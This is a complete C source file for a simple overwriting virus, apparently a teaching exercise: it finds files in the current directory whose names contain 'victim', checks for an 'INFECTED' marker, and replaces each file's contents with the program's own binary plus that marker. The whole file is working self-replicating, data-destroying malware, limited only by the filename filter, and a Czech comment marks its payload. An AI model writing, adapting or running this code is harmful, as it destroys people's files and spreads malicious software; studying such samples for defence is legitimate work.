#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>

const char *virus_flag = "INFECTED";

int is_infected(const char *filename) {
    FILE *file = fopen(filename, "rb");
    if (!file) return 0;
    if (fseek(file, -((long)strlen(virus_flag)), SEEK_END) != 0) {
        fclose(file);
        return 0;
    }
    char buffer[16] = {0};
    fread(buffer, 1, strlen(virus_flag), file);
    fclose(file);
    return (strcmp(buffer, virus_flag) == 0);
}

void infect_file(const char *target, const char *virus_path) {
    // Read virus (this program) into buffer
    FILE *virus = fopen(virus_path, "rb");
    if (!virus) return;
    fseek(virus, 0, SEEK_END);
    long virus_size = ftell(virus);
    rewind(virus);
    char *virus_buf = malloc(virus_size);
    fread(virus_buf, 1, virus_size, virus);
    fclose(virus);

    // Overwrite target file with virus + flag
    FILE *file = fopen(target, "wb");
    if (!file) {
        free(virus_buf);
        return;
    }
    fwrite(virus_buf, 1, virus_size, file);
    fwrite(virus_flag, 1, strlen(virus_flag), file);
    fclose(file);
    free(virus_buf);
}

int process_files(const char *virus_path) {
    DIR *dir = opendir(".");
    if (!dir) return 0;
    struct dirent *entry;
    int found = 0, infected_any = 0;

    while ((entry = readdir(dir)) != NULL) {
        const char *name = entry->d_name;
        size_t len = strlen(name);
        if (strstr(name, "victim") != NULL) {
            struct stat st;
            if (stat(name, &st) == 0 && S_ISREG(st.st_mode)) {
            found = 1;
            if (!is_infected(name)) {
                infect_file(name, virus_path);
                infected_any = 1;
            }
            }
        }
    }
    closedir(dir);
    return (found && infected_any);
}

int main(int argc, char **argv) {
    // argv[0] is the path to this program
    int infected = process_files(argv[0]);
    if (infected) {
        // Payload: vypíše text pouze jednou
        printf("All files infected!\n");
    }
    else
    {
        printf("INFECTED\n");
    }
    return 0;
}
